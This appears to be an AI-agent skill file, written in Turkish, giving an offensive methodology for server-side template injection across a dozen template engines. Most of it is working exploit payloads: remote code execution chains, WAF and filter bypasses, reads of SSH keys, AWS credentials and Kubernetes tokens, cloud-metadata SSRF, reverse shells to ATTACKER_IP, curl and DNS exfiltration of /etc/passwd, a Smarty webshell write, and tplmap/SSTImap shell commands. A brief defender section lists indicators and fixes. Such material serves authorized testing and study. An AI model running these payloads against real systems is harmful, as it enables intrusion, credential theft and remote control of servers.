---
name: offensive-ssti
description: "Server-Side Template Injection (SSTI) kapsayan yoğun metodoloji dosyası: Jinja2, Twig, Freemarker, Velocity, Pebble, Smarty, Mako, Handlebars, ERB, Thymeleaf, EJS, Pug. Motor parmak izi, filtre bypass, blind sömürü, WAF kaçama kodları, SSTI'dan RCE'ye zincirleme. Araçlar: tplmap. CWE-1336. MITRE T1190. Şablon render endpoint'lerini test ederken veya template injection'ı kod çalıştırmaya dönüştürürken kullan."
---

# Server-Side Template Injection (SSTI) -- Saldırı Metodolojisi

SSTI, kullanıcı kontrolünde girdinin sunucu tarafındaki bir şablon stringine bitiştirildiği ve motorun bu girdiyi kod olarak değerlendirdiği her yerde bulunur. Motor, saldırganın verdiği direktifleri çalıştırır; böylece dil çalışma zamanına (runtime) erişim sağlar ve hemen her motorda, ana dilin nesne modeli üzerinden uzaktan kod çalıştırmaya (RCE) ulaşılır. SSTI, ham kullanıcı girdisini `render_template_string()`, `Template()` veya `compile()` gibi fonksiyonlara geçiren her uygulamada karşınıza çıkar.

CWE-1336. MITRE ATT&CK T1190.

## Hızlı İş Akışı

1. Injection yüzeylerini haritalayın: URL parametreleri, POST gövdeleri, JSON değerleri, path segmentleri, headerlar, cookie'ler.
2. Polyglot probe'lar ve motora özgü aritmetik ifadeler enjekte edin; değerlendirme, hata veya boş çıktı sonucunu not edin.
3. Karar ağacı probe'ları, hata imzaları ve değişken numaralandırma yoluyla motor parmak izini çıkarın (bölüm 1).
4. Sunucu tarafında çalıştığını doğrulayın -- istemci tarafı template injection'ı (AngularJS, Vue.js) elene.
5. Bilgi sızdırmaya yükseltin: config, env değişkenleri, secret'lar, iç yollar dump edin.
6. Motora özgü zincirle kod çalıştırma sağlayın; engellenirse bypass tekniklerini uygulayın (bölüm 6).
7. Daha yüksek etki için zincirleme kurun: dosya okuma, cloud metadata'ya SSRF, reverse shell, iç ağda pivot.
8. Benzersiz marker'la yıkıcı olmayan PoC üretin ve istek/yanıt zincirinin tamamını kaydedin.

---

## 1. Motor Tespiti ve Parmak İzi

### 1.1 Polyglot Probe'lar

```text
${{<%[%'"}}%\          Universal polyglot
{{7*7}}                Double-curly arithmetic
{{7*'7'}}              String multiplication (Jinja2 returns 7777777, Twig returns 49)
<%= 7*7 %>             ERB / EJS style
#{7*7}                 Pebble / Pug / Thymeleaf contexts
@(7+7)                 Razor (.NET)
```

Motoru daraltan probe'lar:

```text
{{config}}             Jinja2/Flask config dict
{{_self.env}}          Twig Environment object
{$smarty.version}      Smarty version string
<#assign x=1>          Freemarker (then reference x in dollar-curly)
```

Velocity için `#set( $x = 7 * 7 )` enjekte edin, ardından `$x`'e referans verin.
Thymeleaf/SpEL için `T(java.lang.Math).PI` içeren bir dollar-curly ifadesi enjekte edin.
Mako için `self.module.__name__` içeren bir dollar-curly ifadesi enjekte edin.

### 1.2 Karar Ağacı

```text
{{7*7}} --> 49?
  YES --> {{7*'7'}} --> "7777777"? --> Jinja2/Nunjucks ({{config}} narrows to Flask)
                    --> "49"?      --> Twig
                    --> error?     --> Handlebars
  NO  --> dollar-curly with 7*7 --> 49?
            YES --> dollar-curly with class ref   --> Velocity
                    dollar-curly with T(Math).PI  --> Thymeleaf
                    <#assign x=1> then ref x      --> Freemarker
                    error contains "mako"         --> Mako
            NO  --> <%= 7*7 %> --> 49?
                      error with "erb"/"Erubi"    --> ERB
                      error with "ejs"            --> EJS
                    @(7+7) --> 14?                --> Razor
```

### 1.3 Hata İmzaları

| İmza                                            | Motor           |
|------------------------------------------------|-----------------|
| `jinja2.exceptions.UndefinedError`               | Jinja2          |
| `Twig\Error\SyntaxError`                         | Twig            |
| `freemarker.core.ParseException`                 | Freemarker      |
| `org.apache.velocity.exception`                  | Velocity        |
| `com.mitchellbosecke.pebble.error`               | Pebble          |
| `SmartyCompilerException`                        | Smarty          |
| `mako.exceptions.SyntaxException`                | Mako            |
| `Parse error` with Handlebars context            | Handlebars      |
| `SyntaxError` with ERB path                      | ERB             |
| `org.thymeleaf.exceptions.TemplateProcessing`    | Thymeleaf       |
| `SyntaxError` with `.ejs` path                   | EJS             |
| `Pug:Error`                                      | Pug             |

### 1.4 Blind (Kör) Tespit

**Time-based:** `{{range(99999999)|join}}` (Jinja2), `<%= sleep(5) %>` (ERB).
Java motorları için `T(java.lang.Thread).sleep(5000)` içeren bir dollar-curly enjekte edin.

**OOB DNS:** Burp Collaborator veya interactsh kullanın. Jinja2:
`{{self.__init__.__globals__.__builtins__.__import__('os').popen('nslookup UNIQUE.oastify.com').read()}}` .
Twig: `{{['nslookup UNIQUE.oastify.com']|map('system')}}` .

**Hata çıkarımı:** `{{7*7}}` ile `{{7*'INVALID}}` yanıt davranışını karşılaştırın -- farklı bir
servis davranışı işleme alındığını doğrular.

---

## 2. Jinja2 / Python

Sömürü, MRO gezinmesiyle `object` sınıfına ulaşmayı, alt sınıfları numaralandırmayı
ve `__globals__`/`__builtins__` erişimini temel alır.

### 2.1 MRO Gezisi ve Alt Sınıf Numaralandırması

```python
{{''.__class__.__mro__[1]}}                    # Reach object base class
{{''.__class__.__mro__[1].__subclasses__()}}   # List all subclasses

# Find subprocess.Popen index (varies by Python version -- never hardcode)
{% for cls in ''.__class__.__mro__[1].__subclasses__() %}
  {% if 'Popen' in cls.__name__ %}{{ loop.index0 }}{% endif %}
{% endfor %}
```

### 2.2 RCE Zincirleri

```python
# Via subprocess.Popen (replace INDEX with runtime value)
{{''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate()[0]}}

# Via self.__init__.__globals__
{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}

# Via request.application (Flask)
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}

# Via config object
{{config.__class__.from_envvar.__globals__.__builtins__.__import__('os').popen('id').read()}}

# Via cycler (bypasses some sandboxes)
{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}

# Via lipsum / namespace / joiner globals
{{lipsum.__globals__.os.popen('id').read()}}
{{namespace.__init__.__globals__.os.popen('id').read()}}

# Via warnings module search
{% for x in ().__class__.__base__.__subclasses__() %}
  {% if "warning" in x.__name__ %}
    {{x()._module.__builtins__['__import__']('os').popen('id').read()}}
  {% endif %}
{% endfor %}
```

### 2.3 Dosya İşlemleri ve Bilgi Sızdırma

```python
{{''.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read()}}    # Read file
{{''.__class__.__mro__[1].__subclasses__()[40]('/tmp/x','w').write('y')}} # Write file
{{config}}                                                                # Flask config
{{config['SQLALCHEMY_DATABASE_URI']}}                                     # DB URI
{{request.environ}}                                                       # WSGI env
```

---

## 3. Twig / PHP

### 3.1 Eski Sürüm (Twig 1.x) -- _self.env

```php
{{_self.env.registerUndefinedFilterCallback("system")}}
{{_self.env.getFilter("id")}}
```

### 3.2 Modern (Twig 2.x/3.x) -- Filtre Callback'leri

```php
{{'id'|filter('system')}}                  # filter() with system
{{'id'|filter('passthru')}}                # filter() with passthru
{{['id']|map('system')|join}}              # map() callback
{{['id',0]|sort('system')|join}}           # sort() callback
{{[0,'id']|reduce('system')}}              # reduce() callback
```

### 3.3 Bilgi Sızdırma

```php
{{app.request.server.all|join(',')}}       # Symfony server vars
{{dump(app)}}                              # Full app dump
{{'/etc/passwd'|file_excerpt(1,100)}}      # File read (debug mode)
{{'/etc/passwd'|file_get_contents}}        # If exposed as filter
```

---

## 4. Java Şablon Motorları

### 4.1 Freemarker -- Execute ve ObjectConstructor

Execute sınıfı üzerinden RCE -- `<#assign>` ile bir instance alın, ardından dollar-curly ifadesinde
komutu argüman olarak vererek referans gösterin:

```http
GET /page?input=%3C%23assign+cmd%3D%22freemarker.template.utility.Execute%22%3Fnew()%3E%24%7Bcmd(%22id%22)%7D HTTP/1.1
Host: target.example.com
```

ProcessBuilder için ObjectConstructor:

```html
<#assign obj = "freemarker.template.utility.ObjectConstructor"?new()>
<#assign pb = obj("java.lang.ProcessBuilder", ["sh","-c","id"])>
<#assign proc = pb.start()>
```

### 4.2 Velocity -- Runtime.exec

```java
#set($runtime = $class.inspect("java.lang.Runtime").type.getRuntime())
#set($process = $runtime.exec("id"))
#set($s = $class.inspect("java.util.Scanner").type)
#set($sc = $s.getDeclaredConstructor($process.getInputStream().getClass()).newInstance($process.getInputStream()))
$sc.useDelimiter("\\A").next()
```

### 4.3 Pebble -- Reflection Zinciri

```java
{% set cmd = 'id' %}
{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke(null,null).exec(cmd).inputStream.readAllBytes() %}
{{ (1).TYPE.forName('java.lang.String').constructors[0].newInstance(bytes, 0, bytes.length) }}
```

### 4.4 Thymeleaf -- Ön İşleme (Preprocessing) üzerinden SpEL

Thymeleaf preprocessing, çift alt çizgiyle sarılmış ifadeleri şablon çözümlenmeden önce
değerlendirir. Path değişkenlerine veya parametrelere enjekte edin:

```http
GET /page/__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x HTTP/1.1
Host: target.example.com
```

Dosya okuma:

```http
GET /page/__${T(java.nio.file.Files).readAllLines(T(java.nio.file.Paths).get('/etc/passwd'))}__::.x HTTP/1.1
Host: target.example.com
```

Character referanslarıyla SpEL anahtar kelime bypass'ı:
`T(Character).toString(105).concat(T(Character).toString(100))` ifadesi `id` üretir.

Spring bean erişimi: `@environment.getProperty('spring.datasource.password')` .

---

## 5. Diğer Motorlar

### 5.1 Smarty (PHP)

```php
{$smarty.version}                           # Version disclosure
{php}echo shell_exec('id');{/php}           # If {php} tags enabled (legacy)
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php system($_GET['cmd']); ?>",self::clearConfig())}
{math equation="(\"\\x73\\x79\\x73\\x74\\x65\\x6d\")(\"id\")"}
```

### 5.2 Mako (Python)

Mako, tam çalışma zamanı erişimiyle Python modüllerine derlenir. Block tarzı:

```python
<% import os; result = os.popen('id').read() %>
```

Ardından değişkeni dollar-curly ifadesinde yazdırın. URL kodlanmış tek satır:

```http
GET /page?name=%24%7Bself.module.cache.util.os.popen('id').read()%7D HTTP/1.1
Host: target.example.com
```

### 5.3 ERB (Ruby)

```ruby
<%= system("id") %>                                     # Command exec
<%= `id` %>                                             # Backtick exec
<%= File.open('/etc/passwd').read() %>                  # File read
<%= Rails.application.credentials.secret_key_base %>    # Rails secrets
<%= require 'socket'; f=TCPSocket.open("ATTACKER",4444).to_i; exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f) %>
```

### 5.4 Handlebars (Node.js)

Tasarım gereği logic-less; RCE için prototype pollution veya güvenli olmayan helper'lar gerekir:

```javascript
{{#with "s" as |string|}}
  {{#with "e"}}{{#with split as |conslist|}}
    {{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}
    {{#with string.split as |codelist|}}
      {{this.pop}}{{this.push "return require('child_process').execSync('id')"}}{{this.pop}}
      {{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}
    {{/with}}
  {{/with}}{{/with}}
{{/with}}
```

### 5.5 EJS (Node.js)

```javascript
<%= global.constructor.constructor('return process.mainModule.require("child_process").execSync("id").toString()')() %>
```

`outputFunctionName` üzerinden prototype pollution:

```http
POST /render HTTP/1.1
Content-Type: application/json

{"settings":{"view options":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('id');s"}}}
```

### 5.6 Pug / Nunjucks (Node.js)

Pug:

```javascript
- var x = global.process.mainModule.require('child_process').execSync('id').toString()
p= x
```

Nunjucks:

```javascript
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id').toString()")()}}
```

---

## 6. Filtre ve WAF Bypass

### 6.1 Karakter Kısıtı Bypass'ı (Jinja2)

```python
# Dot blocked -- use |attr() or brackets
{{request|attr('application')}}
{{request['application']}}

# Underscore blocked -- hex encode (\x5f = _)
{{''['\x5f\x5fclass\x5f\x5f']}}
# Or pass via request param: ?a=__class__
{{''|attr(request.args.a)}}

# Brackets/quotes blocked -- chain |attr() with request.args
# URL: ?a=__class__&b=__mro__&c=__subclasses__
{{()|attr(request.args.a)|attr(request.args.b)|last|attr(request.args.c)()}}
```

### 6.2 String İnşası

```python
# Tilde concatenation
{{''|attr('__cla'~'ss__')}}

# Join filter
{{''|attr(['__cla','ss__']|join)}}

# Plus in brackets
{{''['__cla'+'ss__']}}

# chr() construction
{% set chr = ''.__class__.__mro__[1].__subclasses__()[80].__init__.__globals__.__builtins__.chr %}
{{''[chr(95)+chr(95)+chr(99)+chr(108)+chr(97)+chr(115)+chr(115)+chr(95)+chr(95)]}}

# Twig tilde
{{('sys'~'tem')('id')}}
```

### 6.3 Nitelik Erişimi Alternatifleri

```python
{{obj|attr('__class__')}}                   # |attr() filter
{{obj.__getattribute__('__class__')}}       # __getattribute__
{{obj['__class__']}}                        # bracket notation
{{obj|attr('__getitem__')('key')}}          # |attr() + __getitem__
```

### 6.4 Kodlama ve Kaçırma (Smuggling)

```python
# Hex/octal encoding
{{request['\x5f\x5fclass\x5f\x5f']}}
{{request|attr('\137\137class\137\137')}}

# Request parameter smuggling
# URL: ?c=__class__
{{request|attr(request.args.c)}}
# URL: ?f=%s%sclass%s%s&a=_
{{request|attr(request.args.f|format(request.args.a,request.args.a,request.args.a,request.args.a))}}
# URL: ?l=a&a=_&a=_&a=class&a=_&a=_
{{request|attr(request.args.getlist(request.args.l)|join)}}
```

### 6.5 WAF Kaçama Teknikleri

```text
Parameter splitting:     ?a={{&b=7*7&c=}}
HTTP Param Pollution:    ?name={{7*7}}&name=safe (backend takes first, WAF last)
Content-Type confusion:  Submit as application/json when WAF inspects form-urlencoded
Double URL encoding:     %257B%257B7*7%257D%257D
Whitespace injection:    {{ 7 * 7 }}, {%- if 1 -%}49{%- endif -%}
Newline injection:       {{\n7*7\n}} (WAFs may not match cross-line patterns)
```

### 6.6 Motora Özgü Bypass

Freemarker -- `?new()` kısıtlanınca ObjectConstructor kullanın:

```html
<#assign obj = "freemarker.template.utility.ObjectConstructor"?new()>
<#assign pb = obj("java.lang.ProcessBuilder", ["sh","-c","id"])>
```

Thymeleaf -- anahtar kelime filtrelerini atlatmak için stringleri `T(Character).toString()` çağrılarıyla oluşturun.

---

## 7. Blind (Kör) Sömürü

### 7.1 Time-Based (Zaman Tabanlı)

```python
{{range(99999999)|join}}                   # Jinja2: CPU-intensive delay

{% for x in ().__class__.__base__.__subclasses__() %}
  {% if "warning" in x.__name__ %}
    {{x()._module.__builtins__['__import__']('time').sleep(5)}}
  {% endif %}
{% endfor %}                               # Jinja2: explicit sleep
```

```php
{{['sleep 5']|map('system')}}             # Twig
```

```ruby
<%= sleep(5) %>                            # ERB
```

Freemarker: Execute atayın, `"sleep 5"` ile çağırın. Thymeleaf: `T(java.lang.Thread).sleep(5000)`'i preprocessing sarmalayıcısında içeren
dollar-curly kullanın.

### 7.2 OOB DNS Callback'leri

```python
# Jinja2 -- confirm execution
{{self.__init__.__globals__.__builtins__.__import__('os').popen('curl http://UNIQUE.oastify.com').read()}}

# Jinja2 -- exfiltrate data in subdomain
{{self.__init__.__globals__.__builtins__.__import__('os').popen('nslookup $(whoami).UNIQUE.oastify.com').read()}}
```

```php
{{['curl http://UNIQUE.oastify.com']|map('system')}}    # Twig
```

```ruby
<%= `nslookup #{`whoami`.chomp}.UNIQUE.oastify.com` %>   # ERB
```

### 7.3 Hata ve Boolean Çıkarımı

```python
{{config.__class__.__name__ + 1}}          # Type error leaks data in error page
{{1/0}}                                    # Division by zero with engine info

# Boolean blind -- extract character by character
{% if ''.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read()[0] == 'r' %}TRUE{% endif %}
```

---

## 8. Zincirli Sömürü

### 8.1 SSTI'dan SSRF'ye

```python
# Cloud metadata
{{self.__init__.__globals__.__builtins__.__import__('urllib.request').urlopen('http://169.254.169.254/latest/meta-data/iam/security-credentials/').read()}}

# Internal service access
{{self.__init__.__globals__.__builtins__.__import__('urllib.request').urlopen('http://internal-api:8080/admin').read()}}
```

### 8.2 SSTI'dan Dosya Okumaya

```python
{{''.__class__.__mro__[1].__subclasses__()[40]('app.py').read()}}                               # Source code
{{''.__class__.__mro__[1].__subclasses__()[40]('/var/www/config/database.yml').read()}}          # DB creds
{{''.__class__.__mro__[1].__subclasses__()[40]('/home/app/.ssh/id_rsa').read()}}                 # SSH keys
{{''.__class__.__mro__[1].__subclasses__()[40]('/home/app/.aws/credentials').read()}}            # AWS creds
{{''.__class__.__mro__[1].__subclasses__()[40]('/var/run/secrets/kubernetes.io/serviceaccount/token').read()}}  # K8s token
{{''.__class__.__mro__[1].__subclasses__()[40]('/proc/self/environ').read()}}                    # Process env
```

### 8.3 SSTI'dan Reverse Shell'e

Jinja2:
```python
{{self.__init__.__globals__.__builtins__.__import__('os').popen('bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"').read()}}
```

Freemarker: Execute atayın, `bash -c {echo,BASE64_REVSHELL}|{base64,-d}|{bash,-i}` ile
çağırın.

ERB:
```ruby
<%= require 'socket'; f=TCPSocket.open("ATTACKER_IP",4444).to_i; exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f) %>
```

### 8.4 SSTI'dan Yetki Yükseltme Numaralandırmasına

```python
{{self.__init__.__globals__.__builtins__.__import__('os').popen('id && groups').read()}}
{{self.__init__.__globals__.__builtins__.__import__('os').popen('sudo -l 2>&1').read()}}
{{self.__init__.__globals__.__builtins__.__import__('os').popen('find / -perm -4000 -type f 2>/dev/null').read()}}
{{self.__init__.__globals__.__builtins__.__import__('os').popen('uname -a').read()}}
```

### 8.5 SSTI'dan Veri Sızdırmaya

```python
# Chunked DNS exfil
{{self.__init__.__globals__.__builtins__.__import__('os').popen('cat /etc/passwd | base64 -w0 | cut -c1-60 | xargs -I{} nslookup {}.UNIQUE.oastify.com').read()}}

# HTTP POST exfil
{{self.__init__.__globals__.__builtins__.__import__('os').popen('curl -X POST -d @/etc/passwd http://ATTACKER/exfil').read()}}
```

---

## Tespit / Savunucu Görüşü

**Saldırı Göstergeleri (IoA):**
- Girdide şablon sınırlayıcıları: `{{`, `{%`, `<%`, `#{`, `#set(`, `<#assign`.
- MRO karakter dizileri: `__class__`, `__mro__`, `__subclasses__`, `__globals__`, `__builtins__`.
- Java reflection: `getRuntime`, `ProcessBuilder`, `forName`, `T(java.lang`.
- Kullanıcı kaynaklı isteklerden gelen yanıtlarda şablon hataları.

**Kompromi Göstergeleri (IoC):**
- Web worker'lardan beklenmedik alt süreçler (`sh`, `bash`, `curl`, `nslookup`).
- App süreci tarafından `/tmp` sınıvında veya web kökünde açılan yeni dosyalar.
- Callback servislerine veya bilinmeyen IP'lere giden dış bağlantılar.
- 169.254.169.254'e erişmemesi gereken container'lardan cloud metadata erişimi.

**Önleme:**
- Kullanıcı girdisini şablon stringlerine bitiştirmeyin -- şablon değişkenleri kullanın.
- Tehlikeli API'leri CI içinde engelleyin: kullanıcı girdisiyle `render_template_string()`, `Template()`, `Environment.from_string()`.
- Sandbox'ları etkinleştirin: Jinja2 `SandboxedEnvironment`, Freemarker `SAFER_RESOLVER`.
- Twig filtrelerini/fonksiyonlarını güvenli bir allowlist'e kısıtlayın.
- Smarty'de `{php}`'yi, EJS'de `compileDebug`'yi, Thymeleaf'ta SpEL preprocessing'i devre dışı bırakın.
- Uygulamaları minimum yetkiyle, seccomp/AppArmor ile ve salt okunur kök dosya sistemiyle çalıştırın.
- Savunma derinliği olarak WAF kuralları (bypass teknikleri için bkz. bölüm 6).
- CVE'leri takip edin: CVE-2024-22195 (Jinja2 xmlattr bypass), CVE-2024-46507 (Yeti RCE).

---

## Görev Cheat Sheet'i

| Faz           | Aksiyon                                    | Araca / Teknik                     |
|---------------|--------------------------------------------|------------------------------------|
| Recon         | Girdi yansıma noktalarını haritala        | Burp Suite, waybackurls, qsreplace |
| Detection     | Polyglot ve aritmetik probe enjekte et    | ffuf, Burp Intruder, manuel        |
| Fingerprinting| Karar ağacı/hatayla motoru tespit et      | Hata imzaları, değişken probe'ları |
| Validation    | Sunucu tarafı çalışmayı doğrula           | Zamanlama, kaynak incelemesi       |
| Exploitation  | Motora özgü RCE zinciri uygula            | tplmap, SSTImap, TInjA, manuel     |
| Bypass        | WAF/filtrelerden kaç                        | Bölüm 6 teknikleri                 |
| Blind         | OOB, time-based, error-based yöntemler    | Burp Collaborator, interactsh      |
| Escalation    | Dosya okuma, SSRF, shell, privesc zinciri | Bölüm 8 zincirleri                 |
| Proof         | Benzersiz marker'la yıkıcı olmayan PoC    | DNS callback', benzersiz dosya     |

### Araç Hızlı Rehberi

```bash
# tplmap
python tplmap.py -u 'http://target.example.com/page?name=test'              # Basic scan
python tplmap.py -u 'http://target.example.com/page?name=test' -e jinja2    # Force engine
python tplmap.py -u 'http://target.example.com/page' -d 'name=test'         # POST injection
python tplmap.py -u 'http://target.example.com/page?name=test' --os-cmd id  # Execute command
python tplmap.py -u 'http://target.example.com/page?name=test' --os-shell   # Interactive shell

# SSTImap
python3 sstimap.py -u 'https://target.example.com/page?name=test'           # Auto-detect
python3 sstimap.py -u 'https://target.example.com/page?name=test' -S        # Shell
python3 sstimap.py -u 'https://target.example.com/page?name=test' -C 'id'   # Run command

# Parameter discovery
waybackurls http://target.example.com | qsreplace "ssti{{9*9}}" > fuzz.txt
ffuf -u FUZZ -w fuzz.txt -replay-proxy http://127.0.0.1:8080/ -mr "ssti81"
arjun -u http://target.example.com/page --stable
```

---

## Temel Kaynaklar

- PortSwigger Research: https://portswigger.net/research/server-side-template-injection
- PortSwigger SSTI Labs: https://portswigger.net/web-security/server-side-template-injection
- PayloadsAllTheThings SSTI: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection
- HackTricks SSTI: https://book.hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- tplmap: https://github.com/epinna/tplmap
- SSTImap: https://github.com/vladko312/SSTImap
- TInjA: https://github.com/Hackmanit/TInjA
- Jinja2 Sandbox: https://jinja.palletsprojects.com/en/3.1.x/sandbox/
- Spring SpEL: https://docs.spring.io/spring-framework/reference/core/expressions.html
- Freemarker Security: https://freemarker.apache.org/docs/app_faq.html#faq_template_uploading_security
- OWASP SSTI Testing: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Tests/07-Input_Validation_Testing/18-Testing_for_Server-side_Template_Injection
- CWE-1336: https://cwe.mitre.org/data/definitions/1336.html
